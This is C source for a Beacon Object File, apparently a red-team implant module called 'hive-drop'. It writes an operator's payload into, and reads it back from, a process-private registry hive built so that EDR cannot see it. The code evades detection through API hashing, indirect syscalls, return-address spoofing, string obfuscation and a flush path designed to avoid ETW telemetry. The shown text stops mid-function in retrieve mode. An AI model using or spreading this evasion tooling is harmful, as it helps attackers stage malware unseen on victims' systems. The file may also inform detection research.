/*
 * hive-drop -- Process-private app hive staging primitive.
 *
 * Novel 3-step primitive chain:
 *   (1) NtLoadKeyEx with REG_APP_HIVE|REG_PROCESS_PRIVATE|REG_HIVE_NO_RM
 *       mounts an invisible hive namespace under \Registry\A\ that no
 *       other process including EDR can enumerate or access.
 *   (2) REG_BINARY values >= 16,345 bytes trigger the hive v1.4+
 *       big-data cell format ("db" cells). Established hive parsers
 *       (regedit, Registry Explorer, yarp, python-registry) read db
 *       cells; only a triage parser without db support reads the db
 *       header instead of the payload.
 *   (3) NtFlushKey persists dirty hive data to the backing file and
 *       its .LOG1/.LOG2 logs while the calling thread is attached to the
 *       Registry process (a separate minimal process, not System and not
 *       PID 4) via CmpAttachToRegistryProcess ->
 *       KeStackAttachProcess(CmpRegistryProcess+0x8). The thread still
 *       belongs to the calling process; the process an EDR reports for
 *       these writes depends on how it resolves the I/O requestor.
 *       No new IRP_MJ_CREATE fires (existing file handle reused).
 *
 * Zero ETW-TI events across the entire chain.
 * Zero privilege requirements (no SeRestore, no SeBackup).
 * Application-hive namespace (\Registry\A) prevents other processes
 *   from opening these keys by name; kernel registry callbacks still
 *   receive every operation on the hive.
 * The flush I/O runs with the thread attached to the Registry process,
 *   not through a file API call by the calling process.
 *
 * Modes:
 *   0 = stage:    write payload to a hive-backed file
 *   1 = retrieve: read payload from a hive-backed file
 *   2 = cleanup:  delete the backing file
 *
 * Args:
 *   short:    mode (0/1/2)
 *   z-string: backing file path (DOS path)
 *   b-binary: payload data (mode 0 only)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (defined here -- no winternl.h dependency)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    union {
        NTSTATUS  Status;
        PVOID     Pointer;
    };
    ULONG_PTR Information;
} BOF_IOSB;

/* KEY_VALUE_PARTIAL_INFORMATION */
typedef struct {
    ULONG TitleIndex;
    ULONG Type;
    ULONG DataLength;
    UCHAR Data[1];
} BOF_KVPI;

/* ======================================================================
 * Infrastructure (order: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ISYSCALL11 for NtCreateFile (11 params) is provided by syscall.h.
 * NtCreateFile fires IRP_MJ_CREATE which is unavoidable and benign.
 * SCALL11 (spoof.h) handles return-address spoofing for 11-param
 * calls, so this path is fully spoofed like all other syscalls. */

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* H_NTDLL_DLL = 0x22d3b5ed  (defined in resolve.h) */

#define H_NtCreateFile              0x15a5ecdbu
#define H_NtWriteFile               0xd69326b2u
#define H_NtLoadKeyEx               0x818b1eadu
#define H_NtSetValueKey             0xf52d5359u
#define H_NtFlushKey                0x66220a32u
#define H_NtUnloadKey2              0x0b8d13c5u
#define H_NtDeleteFile              0xd914861au
#define H_NtQueryValueKey           0xb4c18a83u
#define H_NtAllocateVirtualMemory   0x6793c34cu
#define H_NtFreeVirtualMemory       0x471aa7e9u

/* ======================================================================
 * Constants
 * ====================================================================== */

/* NtLoadKeyEx flags: REG_APP_HIVE(0x10) | REG_PROCESS_PRIVATE(0x20)
 *                    | REG_HIVE_NO_RM(0x100) = 0x130
 *
 * REG_APP_HIVE: bypasses SeRestorePrivilege check (kernel verified at
 *   CmLoadDifferencingKey+0xad1: test r12_2, 0x10 -> skip privilege).
 * REG_PROCESS_PRIVATE: the hive cannot be mounted by any other process
 *   while in use (winnt.h). Name-based visibility is governed by
 *   REG_APP_HIVE / the \Registry\A namespace, not by this flag.
 * REG_HIVE_NO_RM: requests no KTM Resource Manager. For an application
 *   hive this has no effect: registry transactions are always disabled
 *   for app hives, so no .blf/.regtrans-ms files are created either way.
 */
#define HIVEDROP_FLAGS  0x130u

/* File / registry constants */
#define BOF_OBJ_CI         0x00000040u  /* OBJ_CASE_INSENSITIVE     */
#define BOF_FILE_OVWIF     5u           /* FILE_OVERWRITE_IF         */
#define BOF_FILE_SYNC      0x00000020u  /* FILE_SYNCHRONOUS_IO_NONALERT */
#define BOF_FILE_NONDIR    0x00000040u  /* FILE_NON_DIRECTORY_FILE   */
#define BOF_KV_PARTIAL     2u           /* KeyValuePartialInformation */
#define BOF_REG_BINARY     3u           /* REG_BINARY                */
#define BOF_KEY_SV         0x0002u      /* KEY_SET_VALUE             */
#define BOF_KEY_QV         0x0001u      /* KEY_QUERY_VALUE           */

/* Memory */
#define BOF_MEM_COMMIT     0x00001000u
#define BOF_MEM_RESERVE    0x00002000u
#define BOF_MEM_RELEASE    0x00008000u
#define BOF_PAGE_RW        0x04u        /* PAGE_READWRITE */

/* Hive dimensions */
#define HIVE_TOTAL         8192u
#define HBIN_SZ            4096u

/* Non-zero volatile init for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (zero CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* Store a DWORD (little-endian) at byte offset in a buffer. */
static void put32(BYTE *b, ULONG off, ULONG v)
{
    b[off]     = (BYTE)(v);
    b[off + 1] = (BYTE)(v >> 8);
    b[off + 2] = (BYTE)(v >> 16);
    b[off + 3] = (BYTE)(v >> 24);
}

/* Store a WORD (little-endian) at byte offset. */
static void put16(BYTE *b, ULONG off, USHORT v)
{
    b[off]     = (BYTE)(v);
    b[off + 1] = (BYTE)(v >> 8);
}

/* TSC low 32 bits -- PRNG seed. */
static ULONG bof_tsc(void)
{
#if defined(_WIN64) && !defined(TEST)
    ULONG lo;
    __asm__ volatile ("rdtsc" : "=a"(lo) : : "edx");
    return lo;
#else
    return 0x12345678u;
#endif
}

/* Build NT path \??\<dos> from narrow-char DOS path.
 * Stack-constructed prefix avoids .rdata string residue. */
static int build_nt_path(const char *dos, int dosLen,
                         wchar_t *buf, int maxWc, BOF_USTR *us)
{
    int i, pos = 0;
    if (maxWc < 6) return 0;
    buf[pos++] = 0x5C;  /* \ */
    buf[pos++] = 0x3F;  /* ? */
    buf[pos++] = 0x3F;  /* ? */
    buf[pos++] = 0x5C;  /* \ */
    for (i = 0; i < dosLen && dos[i] && pos < maxWc - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)dos[i];
    buf[pos] = 0;
    us->Length        = (USHORT)(pos * sizeof(wchar_t));
    us->MaximumLength = us->Length + sizeof(wchar_t);
    us->Buffer        = buf;
    return 1;
}

/* Build \Registry\A\{GUID} with LCG-generated GUID.
 * All characters placed as hex immediates -- zero .rdata residue. */
static int build_reg_path(wchar_t *buf, int maxWc, BOF_USTR *us)
{
    ULONG seed;
    int pos, i;

    if (maxWc < 52) return 0;
    pos = 0;

    /* Prefix: \Registry\A\{ */
    buf[pos++] = 0x5C;  /* \ */
    buf[pos++] = 0x52;  /* R */
    buf[pos++] = 0x65;  /* e */
    buf[pos++] = 0x67;  /* g */
    buf[pos++] = 0x69;  /* i */
    buf[pos++] = 0x73;  /* s */
    buf[pos++] = 0x74;  /* t */
    buf[pos++] = 0x72;  /* r */
    buf[pos++] = 0x79;  /* y */
    buf[pos++] = 0x5C;  /* \ */
    buf[pos++] = 0x41;  /* A */
    buf[pos++] = 0x5C;  /* \ */
    buf[pos++] = 0x7B;  /* { */

    /* GUID body: 8-4-4-4-12 hex with dashes (36 chars) */
    seed = bof_tsc();
    for (i = 0; i < 36; i++) {
        ULONG nib;
        if (i == 8 || i == 13 || i == 18 || i == 23) {
            buf[pos++] = 0x2D;  /* - */
            continue;
        }
        seed = seed * 1103515245u + 12345u;
        nib = (seed >> 16) & 0xFu;
        buf[pos++] = (wchar_t)(nib < 10 ? 0x30 + nib : 0x61 + nib - 10);
    }

    buf[pos++] = 0x7D;  /* } */
    buf[pos]   = 0;

    us->Length        = (USHORT)(pos * sizeof(wchar_t));
    us->MaximumLength = us->Length + sizeof(wchar_t);
    us->Buffer        = buf;
    return 1;
}

/*
 * Build a minimal valid registry hive (8192 bytes):
 *   4096-byte base block (regf, v1.5 for big-data support)
 *   4096-byte hbin: root key cell (nk) + security cell (sk) + free cell
 *
 * Layout (hive-data-relative offsets):
 *   0x000: hbin header  (32 bytes)
 *   0x020: root cell nk (88 bytes)
 *   0x078: security sk  (96 bytes)
 *   0x0D8: free cell    (3880 bytes)
 */
static void build_minimal_hive(BYTE *buf)
{
    ULONG i, cksum;

    bof_zero((volatile BYTE *)buf, HIVE_TOTAL);

    /* ---- HBASE_BLOCK ("regf", 4096 bytes at file offset 0x000) ---- */
    put32(buf, 0x000, 0x66676572u);  /* "regf"            */
    put32(buf, 0x004, 1);             /* Sequence1          */
    put32(buf, 0x008, 1);             /* Sequence2          */
    /* 0x00C: Timestamp = 0 (zeroed) */
    put32(buf, 0x014, 1);             /* MajorVersion       */
    put32(buf, 0x018, 5);             /* MinorVersion (1.5) */
    /* 0x01C: Type = 0 (primary) */
    put32(buf, 0x020, 1);             /* Format             */
    put32(buf, 0x024, 0x20);          /* RootCellOffset     */
    put32(buf, 0x028, HBIN_SZ);       /* HiveDataSize       */
    put32(buf, 0x02C, 1);             /* Cluster            */

    /* Checksum: XOR of first 127 DWORDs (offsets 0x000..0x1F8) */
    cksum = 0;
    for (i = 0; i < 127; i++)
        cksum ^= ((ULONG *)buf)[i];
    put32(buf, 0x1FC, cksum);

    /* ---- HBIN header (32 bytes at file offset 0x1000) ---- */
    put32(buf, 0x1000, 0x6E696268u); /* "hbin"   */
    /* 0x1004: BinOffset = 0 */
    put32(buf, 0x1008, HBIN_SZ);      /* BinSize  */

    /* ---- Root cell (nk) at hive offset 0x20 (file 0x1020), 88 bytes ---- *
     * Layout:                                                               *
     *   [+00] LONG  CellSize = -88 (allocated)                             *
     *   [+04] WORD  Signature "nk"                                         *
     *   [+06] WORD  Flags (KEY_HIVE_ENTRY=0x04 | KEY_COMP_NAME=0x20)      *
     *   [+08] QWORD LastWriteTime                                          *
     *   [+10] DWORD AccessBits                                             *
     *   [+14] DWORD Parent (0xFFFFFFFF = none)                             *
     *   [+18] DWORD SubKeyCounts[0] stable                                 *
     *   [+1C] DWORD SubKeyCounts[1] volatile                               *
     *   [+20] DWORD SubKeyLists[0] stable                                  *
     *   [+24] DWORD SubKeyLists[1] volatile                                *
     *   [+28] DWORD ValueList.Count                                        *
     *   [+2C] DWORD ValueList.List                                         *
     *   [+30] DWORD SecurityOffset -> sk cell                              *
     *   [+34] DWORD ClassOffset                                            *
     *   [+38] DWORD MaxNameLen                                             *
     *   [+3C] DWORD MaxClassLen                                            *
     *   [+40] DWORD MaxValueNameLen                                        *
     *   [+44] DWORD MaxValueDataLen                                        *
     *   [+48] DWORD WorkVar                                                *
     *   [+4C] WORD  NameLength                                             *
     *   [+4E] WORD  ClassLength                                            *
     *   [+50] CHAR  Name[] "Root"                                          *
     * -------------------------------------------------------------------- */
    put32(buf, 0x1020, 0xFFFFFFA8u);  /* CellSize: -88      */
    put16(buf, 0x1024, 0x6B6E);       /* "nk"               */
    put16(buf, 0x1026, 0x0024);       /* Flags               */
    put32(buf, 0x1034, 0xFFFFFFFFu);  /* Parent (none)       */
    put32(buf, 0x1040, 0xFFFFFFFFu);  /* SubKeyLists[0]      */
    put32(buf, 0x1044, 0xFFFFFFFFu);  /* SubKeyLists[1]      */
    put32(buf, 0x104C, 0xFFFFFFFFu);  /* ValueList.List      */
    put32(buf, 0x1050, 0x78);         /* SecurityOffset      */
    put32(buf, 0x1054, 0xFFFFFFFFu);  /* ClassOffset         */
    put16(buf, 0x106C, 4);            /* NameLength          */
    buf[0x1070] = 0x52;               /* R                   */
    buf[0x1071] = 0x6F;               /* o                   */
    buf[0x1072] = 0x6F;               /* o                   */
    buf[0x1073] = 0x74;               /* t                   */

    /* ---- Security cell (sk) at hive offset 0x78 (file 0x1078), 96 bytes ---- *
     * [+00] LONG  CellSize = -96                                              *
     * [+04] WORD  Signature "sk"                                              *
     * [+06] WORD  Reserved                                                    *
     * [+08] DWORD Flink (self -- circular single-element list)                *
     * [+0C] DWORD Blink (self)                                                *
     * [+10] DWORD ReferenceCount                                              *
     * [+14] DWORD SecurityDescriptorSize                                      *
     * [+18] BYTE  SecurityDescriptor[72] (self-relative)                      *
     * --------------------------------------------------------------------- */
    put32(buf, 0x1078, 0xFFFFFFA0u);  /* CellSize: -96   */
    put16(buf, 0x107C, 0x6B73);       /* "sk"            */
    put32(buf, 0x1080, 0x78);         /* Flink (self)    */
    put32(buf, 0x1084, 0x78);         /* Blink (self)    */
    put32(buf, 0x1088, 1);            /* ReferenceCount  */
    put32(buf, 0x108C, 72);           /* SD size         */

    /* Self-relative SECURITY_DESCRIPTOR (72 bytes at file 0x1090):
     *   [+00] BYTE  Revision = 1
     *   [+02] WORD  Control  = SE_SELF_RELATIVE | SE_DACL_PRESENT
     *   [+04] DWORD OffsetOwner = 0x30 (-> S-1-5-18)
     *   [+08] DWORD OffsetGroup = 0x3C (-> S-1-5-18)
     *   [+0C] DWORD OffsetSacl  = 0
     *   [+10] DWORD OffsetDacl  = 0x14 (-> ACL below)
     *
     * DACL at SD+0x14 (file 0x10A4), 28 bytes:
     *   ACL header + 1 ACCESS_ALLOWED_ACE granting Everyone KEY_ALL_ACCESS
     *
     * Owner SID at SD+0x30 (file 0x10C0): S-1-5-18 (LocalSystem)
     * Group SID at SD+0x3C (file 0x10CC): S-1-5-18 (LocalSystem)
     */
    buf[0x1090] = 1;                   /* SD Revision      */
    put16(buf, 0x1092, 0x8004);        /* Control           */
    put32(buf, 0x1094, 0x30);          /* OffsetOwner       */
    put32(buf, 0x1098, 0x3C);          /* OffsetGroup       */
    /* 0x109C: OffsetSacl = 0 (zeroed) */
    put32(buf, 0x10A0, 0x14);          /* OffsetDacl        */

    /* DACL: ACL header (8 bytes) */
    buf[0x10A4] = 2;                   /* AclRevision       */
    put16(buf, 0x10A6, 28);            /* AclSize           */
    put16(buf, 0x10A8, 1);             /* AceCount          */
    /* ACCESS_ALLOWED_ACE (20 bytes) */
    /* buf[0x10AC] = 0 -- AceType ACCESS_ALLOWED (zeroed) */
    buf[0x10AD] = 0x03;                /* AceFlags: CI|OI   */
    put16(buf, 0x10AE, 20);            /* AceSize           */
    put32(buf, 0x10B0, 0x000F003Fu);   /* KEY_ALL_ACCESS    */
    /* SID Everyone S-1-1-0 (12 bytes) */
    buf[0x10B4] = 1;                   /* Revision          */
    buf[0x10B5] = 1;                   /* SubAuthorityCount */
    buf[0x10BB] = 1;                   /* Authority[5]=WORLD*/
    /* SubAuthority[0] = 0 (zeroed) */

    /* Owner SID: S-1-5-18 (12 bytes at file 0x10C0) */
    buf[0x10C0] = 1;                   /* Revision          */
    buf[0x10C1] = 1;                   /* SubAuthorityCount */
    buf[0x10C7] = 5;                   /* Authority[5]=NT   */
    put32(buf, 0x10C8, 18);            /* LOCAL_SYSTEM_RID  */

    /* Group SID: S-1-5-18 (12 bytes at file 0x10CC) */
    buf[0x10CC] = 1;
    buf[0x10CD] = 1;
    buf[0x10D3] = 5;
    put32(buf, 0x10D4, 18);

    /* ---- Free cell at hive offset 0xD8 (file 0x10D8) ---- */
    put32(buf, 0x10D8, HBIN_SZ - 0xD8); /* 3880 bytes free */
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else

    datap     parser;
    short     mode;
    char     *filePath    = NULL;
    int       filePathLen = 0;
    char     *payload     = NULL;
    int       payloadLen  = 0;

    PVOID     ntdll   = NULL;
    SC_ENTRY  sc_cl;              /* NtClose (always)                */
    SC_ENTRY  sc_cf, sc_wf;       /* NtCreateFile, NtWriteFile       */
    SC_ENTRY  sc_lk, sc_sv, sc_fk;/* NtLoadKeyEx, NtSetValueKey, NtFlushKey */
    SC_ENTRY  sc_uk;              /* NtUnloadKey2                    */
    SC_ENTRY  sc_df;              /* NtDeleteFile                    */
    SC_ENTRY  sc_qv;              /* NtQueryValueKey                 */
    SC_ENTRY  sc_av, sc_fvm;      /* NtAllocateVirtualMemory, NtFreeVirtualMemory */

    HANDLE    hFile = NULL;
    HANDLE    hRoot = NULL;
    NTSTATUS  st;
    BOF_IOSB  iosb;

    wchar_t   ntPathBuf[320];
    BOF_USTR  ntPathUs;
    BOF_OA    fileOa;

    wchar_t   regPathBuf[64];
    BOF_USTR  regPathUs;
    BOF_OA    regOa;

    /* ---- Null-args guard (MANDATORY: COFFLoader passes go(NULL,0)) ---- */
    if (!args || len < 4) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse arguments ---- */
    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);
    filePath = BeaconDataExtract(&parser, &filePathLen);

    if (!filePath || filePathLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no path");
        g_init = 0; return;
    }

    if (mode == 0) {
        payload = BeaconDataExtract(&parser, &payloadLen);
        if (!payload || payloadLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "no data");
            g_init = 0; return;
        }
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "r0");
        g_init = 0; return;
    }

    /* NtClose always needed (gadget init + handle cleanup) */
    if (!sc_resolve(ntdll, H_NtClose, &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "r1");
        g_init = 0; return;
    }

    /* Mode-specific resolution (minimum surface area) */
    if (mode == 0) {
        if (!sc_resolve(ntdll, H_NtCreateFile,            &sc_cf) ||
            !sc_resolve(ntdll, H_NtWriteFile,             &sc_wf) ||
            !sc_resolve(ntdll, H_NtLoadKeyEx,             &sc_lk) ||
            !sc_resolve(ntdll, H_NtSetValueKey,           &sc_sv) ||
            !sc_resolve(ntdll, H_NtFlushKey,              &sc_fk) ||
            !sc_resolve(ntdll, H_NtUnloadKey2,            &sc_uk) ||
            !sc_resolve(ntdll, H_NtAllocateVirtualMemory, &sc_av) ||
            !sc_resolve(ntdll, H_NtFreeVirtualMemory,     &sc_fvm)) {
            BeaconPrintf(CALLBACK_ERROR, "r2");
            g_init = 0; return;
        }
    } else if (mode == 1) {
        if (!sc_resolve(ntdll, H_NtLoadKeyEx,            &sc_lk) ||
            !sc_resolve(ntdll, H_NtQueryValueKey,         &sc_qv) ||
            !sc_resolve(ntdll, H_NtAllocateVirtualMemory, &sc_av) ||
            !sc_resolve(ntdll, H_NtFreeVirtualMemory,     &sc_fvm) ||
            !sc_resolve(ntdll, H_NtUnloadKey2,            &sc_uk)) {
            BeaconPrintf(CALLBACK_ERROR, "r3");
            g_init = 0; return;
        }
    } else if (mode == 2) {
        if (!sc_resolve(ntdll, H_NtDeleteFile, &sc_df)) {
            BeaconPrintf(CALLBACK_ERROR, "r4");
            g_init = 0; return;
        }
    } else {
        BeaconPrintf(CALLBACK_ERROR, "bad mode");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget (syscall;ret in ntdll .text) ---- */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "r5");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Build NT file path (\??\<dos_path>) ---- */
    if (!build_nt_path(filePath, filePathLen, ntPathBuf, 320, &ntPathUs)) {
        BeaconPrintf(CALLBACK_ERROR, "path");
        g_init = 0; return;
    }

    bof_zero((volatile BYTE *)&fileOa, sizeof(fileOa));
    fileOa.Length     = sizeof(fileOa);
    fileOa.ObjectName = &ntPathUs;
    fileOa.Attributes = BOF_OBJ_CI;

    /* ==============================================================
     * MODE 2: CLEANUP -- delete backing file
     * ============================================================== */
    if (mode == 2) {
        st = ISYSCALL1(&sc_df, &fileOa);
        if (st < 0)
            BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        else
            BeaconPrintf(CALLBACK_OUTPUT, "C");
        g_init = 0;
        return;
    }

    /* ==============================================================
     * MODE 0: STAGE -- write payload to hive-backed file
     *
     * Chain:
     *   1. Create minimal hive v1.5 backing file on disk.
     *   2. NtLoadKeyEx(0x130) -> invisible process-private namespace.
     *   3. NtSetValueKey REG_BINARY (>= 16345 bytes triggers big-data).
     *   4. NtFlushKey -> dirty data written to disk while the thread is
     *      attached to the Registry process (not System, not PID 4).
     *   5. Unload.
     *
     * ETW-TI: NONE across all steps.
     * Minifilter: IRP_MJ_CREATE (file create) from the operator,
     *   IRP_MJ_WRITE at flush issued while attached to the Registry
     *   process, NO IRP_MJ_CREATE at flush (handle reused).
     * ============================================================== */
    if (mode == 0) {
        PVOID  hiveBuf  = NULL;
        SIZE_T hiveSz   = HIVE_TOTAL;

        /* 1. Allocate hive buffer (heap, not stack -- avoids __chkstk_ms) */
        st = ISYSCALL6(&sc_av,
            (HANDLE)(LONG_PTR)-1, &hiveBuf, 0,
            &hiveSz, BOF_MEM_COMMIT | BOF_MEM_RESERVE, BOF_PAGE_RW);
        if (st < 0 || !hiveBuf) {
            BeaconPrintf(CALLBACK_ERROR, "e0: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* 2. Build minimal hive v1.5 in allocated memory */
        build_minimal_hive((BYTE *)hiveBuf);

        /* 3. Create backing file */
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL11(&sc_cf,
            &hFile,
            0x40000000u | 0x00100000u,  /* GENERIC_WRITE | SYNCHRONIZE */
            &fileOa, &iosb,
            NULL,                        /* AllocationSize */
            0x80u,                       /* FILE_ATTRIBUTE_NORMAL */
            0,                           /* ShareAccess = exclusive */
            BOF_FILE_OVWIF,
            BOF_FILE_SYNC | BOF_FILE_NONDIR,
            NULL, 0);
        if (st < 0) {
            BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
            { SIZE_T z = 0; ISYSCALL4(&sc_fvm, (HANDLE)(LONG_PTR)-1, &hiveBuf, &z, BOF_MEM_RELEASE); }
            g_init = 0; return;
        }

        /* 4. Write hive data to file */
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL9(&sc_wf,
            hFile, NULL, NULL, NULL,
            &iosb, hiveBuf, HIVE_TOTAL,
            NULL, NULL);

        /* Free hive buffer immediately (no longer needed) */
        { SIZE_T z = 0; ISYSCALL4(&sc_fvm, (HANDLE)(LONG_PTR)-1, &hiveBuf, &z, BOF_MEM_RELEASE); }
        hiveBuf = NULL;

        if (st < 0) {
            BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
            ISYSCALL1(&sc_cl, hFile);
            g_init = 0; return;
        }

        /* 5. Close file -- kernel reopens internally during hive load */
        ISYSCALL1(&sc_cl, hFile);
        hFile = NULL;

        /* 6. Build random registry path \Registry\A\{GUID} */
        if (!build_reg_path(regPathBuf, 64, &regPathUs)) {
            BeaconPrintf(CALLBACK_ERROR, "e3");
            g_init = 0; return;
        }
        bof_zero((volatile BYTE *)&regOa, sizeof(regOa));
        regOa.Length     = sizeof(regOa);
        regOa.ObjectName = &regPathUs;
        regOa.Attributes = BOF_OBJ_CI;

        /* 7. NtLoadKeyEx -- mount as process-private app hive.
         * CmLoadDifferencingKey -> CmLoadAppKey path.
         * No SeRestorePrivilege required (REG_APP_HIVE bypasses the check).
         * PROCESS_PRIVATE: hive invisible to all other processes. */
        hRoot = NULL;
        st = ISYSCALL8(&sc_lk,
            &regOa,                      /* TargetKey         */
            &fileOa,                     /* SourceFile        */
            HIVEDROP_FLAGS,              /* 0x130             */
            NULL, NULL,                  /* TrustClass, Event */
            BOF_KEY_SV,                  /* DesiredAccess     */
            &hRoot,                      /* RootHandle out    */
            NULL);                       /* IoStatusBlock     */
        if (st < 0 || !hRoot) {
            BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* 8. NtSetValueKey -- write payload as REG_BINARY.
         * Values >= 16345 bytes (0x3FD9) trigger big-data cell format
         * (CmpSetValueDataNew checks HHIVE.Version (offset 0xE0 in the
         * build 26100 listings) >= 4 AND size >= 0x3FD9).
         * Established parsers read db cells; only a triage parser without
         * db support reads the db header instead of the data. */
        {
            wchar_t   vn[2];
            BOF_USTR  vnUs;
            vn[0] = 0x44;  /* D */
            vn[1] = 0;
            vnUs.Length = 2;
            vnUs.MaximumLength = 4;
            vnUs.Buffer = vn;

            st = ISYSCALL6(&sc_sv,
                hRoot, &vnUs, 0,
                BOF_REG_BINARY, payload, (ULONG)payloadLen);
        }
        if (st < 0) {
            BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
            ISYSCALL1(&sc_cl, hRoot);
            ISYSCALL2(&sc_uk, &regOa, 0);
            g_init = 0; return;
        }

        /* 9. NtFlushKey -- persist dirty cells to backing file.
         * Kernel path: NtFlushKey -> CmpAttachToRegistryProcess(&var)
         *   -> KeStackAttachProcess(CmpRegistryProcess+0x8, ...)
         *   -> CmpFlushHive(hive, 0)
         *   -> CmpDetachFromRegistryProcess(&var)
         *
         * The disk I/O runs with the thread attached to the Registry
         * process (a separate minimal process, not System/PID 4); the
         * thread still belongs to the calling process.
         * Minifilter sees IRP_MJ_WRITE to the already-open hive/log files,
         * the same path a normal registry flush takes.
         * No new IRP_MJ_CREATE: the existing file handle is reused.
         * No privilege requirement (kernel uses access=0 for handle check). */
        st = ISYSCALL1(&sc_fk, hRoot);
        if (st < 0) {
            BeaconPrintf(CALLBACK_ERROR, "e6: 0x%08lx", (unsigned long)st);
            ISYSCALL1(&sc_cl, hRoot);
            ISYSCALL2(&sc_uk, &regOa, 0);
            g_init = 0; return;
        }

        /* 10. Cleanup: close key handle, unload hive */
        ISYSCALL1(&sc_cl, hRoot);
        hRoot = NULL;
        ISYSCALL2(&sc_uk, &regOa, 0);

        BeaconPrintf(CALLBACK_OUTPUT, "S %d", payloadLen);
        g_init = 0;
        return;
    }

    /* ==============================================================
     * MODE 1: RETRIEVE -- read payload from hive-backed file
     * ============================================================== */
    if (mode == 1) {
        PVOID     dataBuf  = NULL;
        SIZE_T    dataSz   = 0;
        wchar_t   vn[2];
        BOF_USTR  vnUs;
        BOF_KVPI  probe;
        ULONG     needed   = 0;

        /* Value name on stack */
        vn[0] = 0x44;  /* D */
        vn[1] = 0;
        vnUs.Length = 2;
        vnUs.MaximumLength = 4;
        vnUs.Buffer = vn;

        /* 1. Build registry path */
        if (!build_reg_path(regPathBuf, 64, &regPathUs)) {
            BeaconPrintf(CALLBACK_ERROR, "e1");
            g_init = 0; return;
        }
        bof_zero((volatile BYTE *)&regOa, sizeof(regOa));
        regOa.Length     = sizeof(regOa);
        regOa.ObjectName = &regPathUs;
        regOa.Attributes = BOF_OBJ_CI;

        /* 2. NtLoadKeyEx -- load hive for reading */
        hRoot = NULL;
        st = ISYSCALL8(&sc_lk,
            &regOa, &fileOa, HIVEDROP_FLAGS,
            NULL, NULL, BOF_KEY_QV, &hRoot, NULL);
        if (st < 0 || !hRoot) {
            BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }

        /* 3. Probe value: KeyValuePartialInformation with small buffer */
        bof_zero((volatile BYTE *)&probe, sizeof(probe));
        st = ISYSCALL6(&sc_qv,
            hRoot, &vnUs, BOF_KV_PARTIAL,
            &probe, (ULONG)sizeof(probe), &needed);

        /* Success: tiny value fit entirely in probe buffer */
        if (st == 0) {
            if (probe.DataLength > 0 &&
                probe.DataLength <= (sizeof(probe) - 12u))
                BeaconOutput(CALLBACK_OUTPUT, (const char *)probe.Data,
                             (int)probe.DataLength);
            BeaconPrintf(CALLBACK_OUTPUT, "R %lu",
                         (unsigned long)probe.DataLength);
            ISYSCALL1(&sc_cl, hRoot);
            ISYSCALL2(&sc_uk, &regOa, 0);
            g_init = 0; return;
        }

        /* Expect STATUS_BUFFER_OVERFLOW or STATUS_BUFFER_TOO_SMALL */
        if (st != (NTSTATUS)0x80000005L &&
            st != (NTSTATUS)0xC0000023L) {
            BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
            goto retr_done;
        }
        if (needed < 12 || needed > 0x40000000u) {
            BeaconPrintf(CALLBACK_ERROR, "e3: sz");
            goto retr_done;
        }

        /* 4. Allocate buffer (W^X: RW only, never execute) */
        dataSz = (SIZE_T)needed;
        st = ISYSCALL6(&sc_av,
            (HANDLE)(LONG_PTR)-1,       /* NtCurrentProcess */
            &dataBuf, 0,
            &dataSz,
            BOF_MEM_COMMIT | BOF_MEM_RESERVE,
            BOF_PAGE_RW);
        if (st < 0 || !dataBuf) {
            BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
            goto retr_done;
        }

        /* 5. Full query */
        needed = 0;
        st = ISYSCALL6(&sc_qv,
            hRoot, &vnUs, BOF_KV_PARTIAL,
            dataBuf, (ULONG)dataSz, &needed);
        if (st < 0) {
